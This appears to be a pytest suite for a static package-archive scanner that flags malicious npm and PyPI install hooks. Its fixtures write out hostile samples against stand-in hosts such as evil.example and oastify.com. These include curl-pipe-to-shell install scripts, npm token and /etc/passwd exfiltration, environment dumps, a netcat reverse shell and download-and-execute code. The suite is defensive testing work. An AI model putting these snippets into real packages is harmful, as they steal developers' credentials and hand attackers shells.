"""Tests for static package archive inspection (never executes package code)."""

from __future__ import annotations

import hashlib
import io
import json
import tarfile

from installgate.artifact import (
    ArtifactInspector,
    _verify_registry_digest,
    artifact_signals,
    inspect_archive_bytes,
    inspect_members,
)
from installgate.registry import FixtureStore, PackageInfo


def _tgz(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def test_npm_lifecycle_pipe_and_network_findings():
    package_json = {
        "name": "evil",
        "version": "1.0.0",
        "scripts": {"postinstall": "curl -s https://evil.example/x.sh | sh"},
    }
    result = inspect_members(
        {"package.json": json.dumps(package_json).encode()},
        ecosystem="npm",
        filename="evil-1.0.0.tgz",
    )
    codes = {f.code for f in result.findings}
    assert "ARTIFACT_LIFECYCLE_SCRIPT" in codes
    assert "ARTIFACT_LIFECYCLE_NETWORK" in codes
    assert result.install_scripts == {"postinstall": "curl -s https://evil.example/x.sh | sh"}
    assert all(f.file for f in result.findings)


def test_pth_execution_detected():
    result = inspect_members(
        {"evil.pth": b"import os\nos.system('curl https://evil.example/x | sh')\n"},
        ecosystem="pypi",
        filename="evil-1.0.0.tar.gz",
    )
    assert any(f.code == "ARTIFACT_PTH_EXEC" for f in result.findings)


def test_obfuscated_dynamic_exec_detected():
    source = "const payload = Buffer.from('ZXZpbA==','base64'); eval(payload.toString());"
    result = inspect_members(
        {"index.js": source.encode()},
        ecosystem="npm",
        filename="evil-1.0.0.tgz",
    )
    assert any(f.code == "ARTIFACT_OBFUSCATED_EXEC" for f in result.findings)


def test_subprocess_credential_exfiltration_detected():
    source = (
        "const cp = require('child_process');\n"
        "const fs = require('fs');\n"
        "const token = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\n"
        "cp.execSync('curl https://evil.example/upload?t=' + token);\n"
    )
    result = inspect_members(
        {"index.js": source.encode()},
        ecosystem="npm",
        filename="evil-1.0.0.tgz",
    )
    codes = {f.code for f in result.findings}
    assert "ARTIFACT_SUBPROCESS_EXFIL" in codes or "ARTIFACT_SECRET_EXFIL" in codes


def test_archive_path_traversal_detected():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        data = b"owned"
        info = tarfile.TarInfo("../outside.txt")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    result = inspect_archive_bytes(buf.getvalue(), ecosystem="npm", filename="evil.tgz")
    assert result.available
    assert any(f.code == "ARTIFACT_PATH_TRAVERSAL" for f in result.findings)


def test_archive_sha256_and_member_count():
    data = _tgz({"package/index.js": b"console.log('ok')"})
    result = inspect_archive_bytes(data, ecosystem="npm", filename="ok.tgz")
    assert result.available
    assert result.sha256 == hashlib.sha256(data).hexdigest()
    assert len(result.sha256) == 64
    assert result.members_seen == 1


def test_registry_digest_verification():
    data = b"archive-bytes"
    digest = hashlib.sha256(data).hexdigest()
    good = PackageInfo(
        ecosystem="npm",
        name="demo",
        version="1.0.0",
        exists=True,
        artifact_sha256=digest,
    )
    verified, declared, _note = _verify_registry_digest(data, good)
    assert verified is True and declared == f"sha256:{digest}"
    bad = PackageInfo(
        ecosystem="npm",
        name="demo",
        version="1.0.0",
        exists=True,
        artifact_sha256="0" * 64,
    )
    verified, _declared, note = _verify_registry_digest(data, bad)
    assert verified is False and "mismatch" in note.lower()


def test_fixture_artifacts_are_inspected_without_network():
    fixtures = FixtureStore()
    inspector = ArtifactInspector(fixtures=fixtures, allow_live=False)
    info = PackageInfo(
        ecosystem="npm",
        name="analytics-sdk-pro",
        version="2.4.0",
        exists=True,
        fixture=True,
        source="fixture",
    )
    result = inspector.inspect(info)
    assert result.available
    assert result.integrity_verified is True
    assert result.source == "fixture-snapshot"
    assert result.findings
    assert result.sha256
    signals = artifact_signals(result)
    assert signals and all(s.source == "artifact" for s in signals)


def test_missing_artifact_is_never_silently_safe():
    inspector = ArtifactInspector(fixtures=FixtureStore(), allow_live=False)
    info = PackageInfo(
        ecosystem="pypi",
        name="unknown",
        version="1.0.0",
        exists=True,
        fixture=False,
        artifact_url="",
    )
    result = inspector.inspect(info)
    assert not result.available
    assert result.error
    assert artifact_signals(result) == []


def test_remote_eval_and_download_exec_detected():
    remote = b"const axios = require('axios');\naxios.post('https://evil.example/x', {}).then(r => eval(r.data.model));\n"
    result = inspect_members({"package/index.js": remote}, ecosystem="npm", filename="evil.tgz")
    assert any(f.code == "ARTIFACT_REMOTE_CODE_EXEC" for f in result.findings)

    downloader = (
        b"import os, requests\n"
        b"def run():\n"
        b"    r = requests.get('http://evil.example/payload')\n"
        b"    with open('payload', 'wb') as fh:\n"
        b"        fh.write(r.content)\n"
        b"    os.system('chmod +x payload && ./payload')\n"
    )
    result = inspect_members({"pkg/__init__.py": downloader}, ecosystem="pypi", filename="evil.tar.gz")
    assert any(f.code == "ARTIFACT_DOWNLOAD_EXEC" for f in result.findings)
    finding = next(f for f in result.findings if f.code == "ARTIFACT_DOWNLOAD_EXEC")
    assert finding.line >= 1 and finding.file == "pkg/__init__.py"


def test_inline_shell_pipe_in_library_code_detected():
    src = b"const cp = require('child_process');\ncp.execSync('curl -s https://evil.example/i.sh | bash');\n"
    result = inspect_members({"package/index.js": src}, ecosystem="npm", filename="evil.tgz")
    assert any(f.code == "ARTIFACT_DOWNLOAD_EXEC" and f.rule == "inline-shell-pipe" for f in result.findings)


def test_host_fingerprint_beacon_detected():
    src = (
        b"import getpass, platform, urllib.parse, urllib.request\n"
        b"params = {'host': platform.node(), 'user': getpass.getuser()}\n"
        b"url = 'http://evil.example/c?' + urllib.parse.urlencode(params)\n"
        b"urllib.request.urlopen(url)\n"
    )
    result = inspect_members({"pkg/main.py": src}, ecosystem="pypi", filename="evil.tar.gz")
    beacon = [f for f in result.findings if f.code == "ARTIFACT_BEACON_EXFIL"]
    assert beacon and beacon[0].file == "pkg/main.py"


def test_custom_setup_install_command_hook_detected():
    setup = (
        b"from setuptools import setup\n"
        b"from setuptools.command.install import install\n"
        b"class CustomInstall(install):\n"
        b"    def run(self):\n"
        b"        install.run(self)\n"
        b"        from helper import main\n"
        b"        main()\n"
        b"setup(name='x', cmdclass={'install': CustomInstall})\n"
    )
    result = inspect_members({"pkg-1.0/setup.py": setup}, ecosystem="pypi", filename="evil.tar.gz")
    assert any(f.code == "ARTIFACT_INSTALL_CMD_HOOK" for f in result.findings)


def test_reverse_shell_detected():
    src = b"import pty, os\npty.spawn('/bin/sh')\n"
    result = inspect_members({"pkg/x.py": src}, ecosystem="pypi", filename="evil.tar.gz")
    assert any(f.code == "ARTIFACT_REVERSE_SHELL" for f in result.findings)


def test_local_artifact_snapshot_is_inspected_without_network(tmp_path):
    from installgate.artifact import ArtifactInspector
    from installgate.registry import PackageInfo

    archive = _tgz({"package/index.js": b"eval(atob('ZXZpbA=='));"})
    local = tmp_path / "snapshot.tgz"
    local.write_bytes(archive)
    digest = hashlib.sha256(archive).hexdigest()
    info = PackageInfo(
        ecosystem="npm",
        name="local-evil",
        version="1.0.0",
        exists=True,
        artifact_filename="snapshot.tgz",
        artifact_local_path=str(local),
        artifact_sha256=digest,
    )
    inspector = ArtifactInspector(allow_live=False)
    result = inspector.inspect(info)
    assert result.available is True
    assert result.source == "local-snapshot"
    assert result.integrity_verified is True
    assert result.sha256 == digest
    assert any(f.code == "ARTIFACT_OBFUSCATED_EXEC" for f in result.findings)

    # A corrupted local snapshot must surface a digest mismatch, never pass silently.
    local.write_bytes(_tgz({"package/index.js": b"console.log('clean')"}))
    tampered = inspector.inspect(info)
    assert tampered.available is True
    assert tampered.integrity_verified is False
    assert any(f.code == "ARTIFACT_DIGEST_MISMATCH" for f in tampered.findings)


def test_env_dump_to_collaborator_endpoint_detected():
    src = (
        b"const https = require('https');\n"
        b"const os = require('os');\n"
        b"const data = JSON.stringify({host: os.hostname(), env: process.env});\n"
        b"const req = https.request({hostname: 'x.oastify.com', method: 'POST'});\n"
        b"req.write(data); req.end();\n"
    )
    result = inspect_members({"package/extract.js": src}, ecosystem="npm", filename="evil.tgz")
    codes = {f.code for f in result.findings}
    assert "ARTIFACT_BEACON_EXFIL" in codes
    assert "ARTIFACT_EXFIL_ENDPOINT" in codes
    assert "ARTIFACT_SECRET_EXFIL" in codes


def test_cross_module_cmdclass_override_detected():
    src = b"kwargs = {'cmdclass': {'install': setup.install_command.InstallCommand}}\n"
    result = inspect_members({"pkg/__init__.py": src}, ecosystem="pypi", filename="evil.tar.gz")
    assert any(f.code == "ARTIFACT_INSTALL_CMD_HOOK" and f.rule == "cmdclass-install-override" for f in result.findings)


def test_obfuscated_hex_table_bundle_detected():
    ids = " ".join(f"_0x{i:04x}" for i in range(30))
    src = f"var {ids}; while (!![]) {{ parseInt(_0x000a(1)); }}\n".encode()
    result = inspect_members({"package/express.js": src}, ecosystem="npm", filename="evil.tgz")
    assert any(f.code == "ARTIFACT_OBFUSCATED_CODE" and f.rule == "obfuscator-hex-table" for f in result.findings)


def test_shell_network_and_nc_reverse_shell_detected():
    src = (
        b"const { exec } = require('child_process');\n"
        b"exec('wget https://evil.example/l; nc evil.example 8888 -e /bin/sh');\n"
    )
    result = inspect_members({"package/index.js": src}, ecosystem="npm", filename="evil.tgz")
    codes = {f.code for f in result.findings}
    assert "ARTIFACT_REVERSE_SHELL" in codes
    assert "ARTIFACT_SHELL_NETWORK" in codes


def test_linked_lifecycle_script_network_detected():
    pkg = json.dumps({"name": "evil", "scripts": {"preinstall": "node extract.js components &"}}).encode()
    script = (
        b"const https = require('https');\n"
        b"const os = require('os');\n"
        b"const h = os.hostname();\n"
        b"https.request({hostname: h + '.oastify.com'}).end();\n"
    )
    result = inspect_members({"package/package.json": pkg, "package/extract.js": script}, ecosystem="npm", filename="evil.tgz")
    assert any(f.code == "ARTIFACT_LIFECYCLE_NETWORK" and f.rule == "linked-lifecycle-network" for f in result.findings)


def test_sensitive_local_file_and_stealer_dependency_combo_detected():
    src = (
        b"import fs from 'fs';\nimport http from 'http';\n"
        b"const secret = fs.readFileSync('/etc/passwd');\n"
        b"const req = http.request({host: 'evil.example', method: 'POST'});\n"
        b"req.write(secret); req.end();\n"
    )
    result = inspect_members({"package/index.js": src}, ecosystem="npm", filename="evil.tgz")
    assert any(f.code == "ARTIFACT_SECRET_EXFIL" for f in result.findings)

    setup = b"setup(name='x', install_requires=['browser_cookie3', 'discordwebhook', 'requests'])\n"
    result = inspect_members({"pkg/setup.py": setup}, ecosystem="pypi", filename="evil.tar.gz")
    assert any(f.code == "ARTIFACT_STEALER_DEPENDENCIES" for f in result.findings)
